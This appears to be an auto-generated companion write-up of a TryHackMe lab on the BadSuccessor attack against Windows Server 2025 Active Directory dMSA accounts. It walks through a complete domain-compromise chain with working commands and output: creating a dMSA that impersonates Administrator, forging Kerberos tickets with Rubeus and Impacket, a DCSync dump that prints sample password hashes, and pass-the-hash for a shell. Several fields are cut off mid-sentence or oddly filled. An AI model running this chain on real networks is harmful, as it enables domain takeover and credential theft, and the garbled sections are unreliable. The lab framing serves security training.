# AD BadSuccessor — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-FB97EAA43648E4AB`
> Repository: Telieou-source/Try_Hack_Me_Writeups
> Original path: Writeups/TryHackMe - AD BadSuccessor - Writeup.md
> Source: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Writeups/TryHackMe%20-%20AD%20BadSuccessor%20-%20Writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** TryHackMe
**Difficulty:** 

## Description

BadSuccessor is a privilege escalation attack discovered in 2025 by Yuval Gordon at Akamai. It abuses a feature of Windows Server 2025 Active Directory called delegated Managed Service Accounts (dMSA) — specifically, the migration mechanic that allows a dMSA to "succeed" another account and inherit its privileges. The core issue: if a low-privileged user has CreateChild rights over an Organizational Unit (OU) in AD, they can create a dMSA object in that OU and configure it to impersonate any account in the domain — including Domain Admin. The dMSA migration system was designed to simplify service account transitions, but the permission model for creating dMSA objects wasn't sufficiently locked down, creating a path from CreateChild on an OU to full domain compromise. This room walks through the attack from both a Windows and Linux perspective, using two different toolchains to achieve th

## Concept

The dMSA migration feature was introduced in Windows Server 2025 to let administrators retire old service accounts gracefully. The intended flow: 1. Create a dMSA 2. Link it to the old service account via msDS-ManagedAccountPrecededByLink 3. Set msDS-DelegatedMSAState to indicate migration is complete 4. The KDC now issues tickets for the dMSA that include the old account's credentials The flaw: steps 2 and 3 can be performed by anyone with CreateChild on an OU — no special "migration admin" right required. An attacker can link a dMSA to any account in the domain (including Administrator) and mark the migration as complete without actually migrating anything. The KDC has no way to verify the

## Objective

The output confirms msDS-DelegatedManagedServiceAccount: CREATE_CHILD on OU=LabOU — same permission the PowerShell script found, verified through a direct LDAP query.

## Prerequisites

- Add the DC to /etc/hosts: Install bloodyAD via uv:

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Task 4 — Reconnaissance: Who Can Create dMSAs?
- Step 1 — Create and Weaponize the dMSA
- Step 2 — Get a TGT for the Current User
- Step 3 — Request a krbtgt Ticket as the dMSA

## Tools

curl, python, file, git, impacket

## Phases

### recon: Task 4 — Reconnaissance: Who Can Create dMSAs?

Before exploiting anything, we need to identify which accounts have the necessary permissions. The room provides Get-BadSuccessorOUPermissions.ps1, a script that searches AD for accounts with CreateChild, GenericAll, WriteDACL, or WriteOwner rights over OUs. Running it on the Windows machine: Three accounts have the necessary rights over LabOU. We're operating as tbyte, which is on the list. The third account is ditall. Q1 Answer: ditall The key finding here is the specific permission: msDS-Dele

```bash
cd C:\PoC\
.\Get-BadSuccessorOUPermissions.ps1
```

**Expected:** Identity         OUs
--------         ---
TRYHACKME\hmann  {OU=LabOU,DC=tryhackme,DC=local}
TRYHACKME\tbyte  {OU=LabOU,DC=tryhackme,DC=local}
TRYHACKME\ditall {OU=LabOU,DC=tryhackme,DC=local}
[...]

### analysis: Step 1 — Create and Weaponize the dMSA

What SharpSuccessor does under the hood: 1. Creates a new dMSA computer object (pentest_dmsa$) in LabOU 2. Sets msDS-ManagedAccountPrecededByLink to point at the Administrator's DN — telling the DC this dMSA "succeeded" Administrator 3. Sets msDS-DelegatedMSAState to 2 (migration complete) — telling the DC the migration already happened 4. Grants the current user (tbyte) rights to use the dMSA The DC is now configured to believe that pentest_dmsa$ legitimately inherited Administrator's credentia

```bash
.\SharpSuccessor.exe add /path:"ou=LabOU,dc=tryhackme,dc=local" /account:tbyte /name:pentest_dmsa /impersonate:Administrator
```

**Expected:** [+] Created dMSA object 'CN=pentest_dmsa' in 'ou=LabOU,dc=tryhackme,dc=local'
[+] Successfully weaponized dMSA object

### analysis: Step 2 — Get a TGT for the Current User

tgtdeleg abuses Kerberos unconstrained delegation to extract the current user's TGT directly from memory via a legitimate Windows API call. The /nowrap flag outputs the base64 ticket on a single line for easy copy-paste. This gives us tbyte's TGT — which we'll use in the next step to request a ticket as the dMSA.

```bash
.\Rubeus.exe tgtdeleg /nowrap
```

**Expected:** outputs the base64 ticket on a single line for easy copy-paste.

### analysis: Step 3 — Request a krbtgt Ticket as the dMSA

This is the critical step. Rubeus sends a TGS-REQ to the KDC asking for a ticket for pentest_dmsa$. Because the DC believes pentest_dmsa$ succeeded Administrator, it issues a ticket that carries Administrator's privileges. The /dmsa flag tells Rubeus to follow the dMSA Kerberos protocol path; /ptt injects the ticket directly into the current session's memory.

```bash
.\Rubeus.exe asktgs /targetuser:pentest_dmsa$ /service:krbtgt/tryhackme.local /opsec /dmsa /nowrap /ptt /ticket:
```

**Expected:** [+] TGS request successful!
[+] Ticket successfully imported!
ServiceName : krbtgt/TRYHACKME.LOCAL
UserName    : pentest_dmsa$ (NT_PRINCIPAL)

### analysis: Step 4 — Request a CIFS Ticket for the Domain Controller

Using the krbtgt ticket from Step 3, we now request a CIFS (SMB) service ticket for the domain controller. With this in memory, we have full SMB access to the DC as Administrator.

```bash
.\Rubeus.exe asktgs /user:pentest_dmsa$ /service:cifs/DC-LAB2025-01.tryhackme.local /opsec /dmsa /nowrap /ptt /ticket:
```

### flag_recovery: Step 5 — Read the Flag

Flag: <REDACTED_FLAG>

```bash
dir \\DC-LAB2025-01.tryhackme.local\c$\Users\Administrator\Desktop\
type \\DC-LAB2025-01.tryhackme.local\c$\Users\Administrator\Desktop\flag.txt
```

### flag_recovery: Step 5 — Read the Flag (command 2)

Flag: <REDACTED_FLAG>

Documented artifact:
<REDACTED_FLAG>

### analysis: Step 1 — Verify Permissions

The output confirms msDS-DelegatedManagedServiceAccount: CREATE_CHILD on OU=LabOU — same permission the PowerShell script found, verified through a direct LDAP query.

```bash
bloodyAD -d tryhackme.local -u 'tbyte' -p 'P@SSw0rd345' \
  --host DC-LAB2025-01.tryhackme.local get writable --detail
```

**Expected:** output confirms msDS-DelegatedManagedServiceAccount: CREATE_CHILD on OU=LabOU — same permission the PowerShell script found, verified through a direct LDAP query.

### analysis: Step 2 — Create the dMSA and Get a TGT (One Command)

bloodyAD wraps the entire SharpSuccessor + Rubeus tgtdeleg + asktgs sequence into a single command. It creates the weaponized dMSA, requests a TGT impersonating Administrator, and saves everything to a ccache file in one shot: The --prepatch flag is important here — it skips writing the msDS-Superseded* attributes on the target object, which some DC patch levels require to avoid access errors.

```bash
bloodyAD -d tryhackme.local -u 'tbyte' -p 'P@SSw0rd345' \
  --host DC-LAB2025-01.tryhackme.local \
  add badSuccessor pentest3_dmsa \
  --ou "OU=LabOU,DC=tryhackme,DC=local" --prepatch
```

**Expected:** [*] Creating DMSA pentest3_dmsa$ in OU=LabOU,DC=tryhackme,DC=local
[*] Impersonating: CN=Administrator,CN=Users,DC=tryhackme,DC=local
[+] dMSA TGT stored in ccache file pentest3_dmsa_Gd.ccache

### analysis: Step 3 — Get a CIFS Service Ticket

Impacket's getST.py reads the ccache from the KRB5CCNAME environment variable and requests a CIFS service ticket for the DC using Kerberos authentication.

```bash
export KRB5CCNAME=pentest3_dmsa_Gd.ccache
python3 /usr/share/doc/python3-impacket/examples/getST.py \
  -dc-ip {target_ip} \
  -spn 'cifs/DC-LAB2025-01.tryhackme.local' \
  'tryhackme.local/pentest3_dmsa$' -k -no-pass
```

### exfiltration: Step 4 — DCSync to Dump All Hashes

With CIFS access as Administrator, secretsdump.py performs a DCSync attack — replicating the NTDS.DIT database using the legitimate DRSUAPI replication protocol. This dumps every password hash in the domain:

```bash
export KRB5CCNAME='pentest3_dmsa$@cifs_DC-LAB2025-01.tryhackme.local@TRYHACKME.LOCAL.ccache'
python3 /usr/share/doc/python3-impacket/examples/secretsdump.py \
  -k -no-pass 'pentest3_dmsa$'@DC-LAB2025-01.tryhackme.local
```

**Expected:** Administrator:500:aad3b435b51404eeaad3b435b51404ee:984f755c74dda5d1ec46091043976fec:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:52c43c39a2e4a1bef1cf81e06dbc9e06:::
[... all domain accounts ...]

### exploitation: Step 5 — Pass-the-Hash for an Interactive Shell

Same flag, same domain admin access — achieved entirely from Linux without touching a Windows machine.

```bash
python3 /usr/share/doc/python3-impacket/examples/wmiexec.py \
  'tryhackme.local/administrator@{target_ip}' \
  -hashes :984f755c74dda5d1ec46091043976fec
```

## Source

- Repository: `Telieou-source/Try_Hack_Me_Writeups`
- Path: `Writeups/TryHackMe - AD BadSuccessor - Writeup.md`
- Commit: `9748e71cb35742cf066b7972af5ea47bd254e65f`
- URL: https://github.com/Telieou-source/Try_Hack_Me_Writeups/blob/9748e71cb35742cf066b7972af5ea47bd254e65f/Writeups/TryHackMe%20-%20AD%20BadSuccessor%20-%20Writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
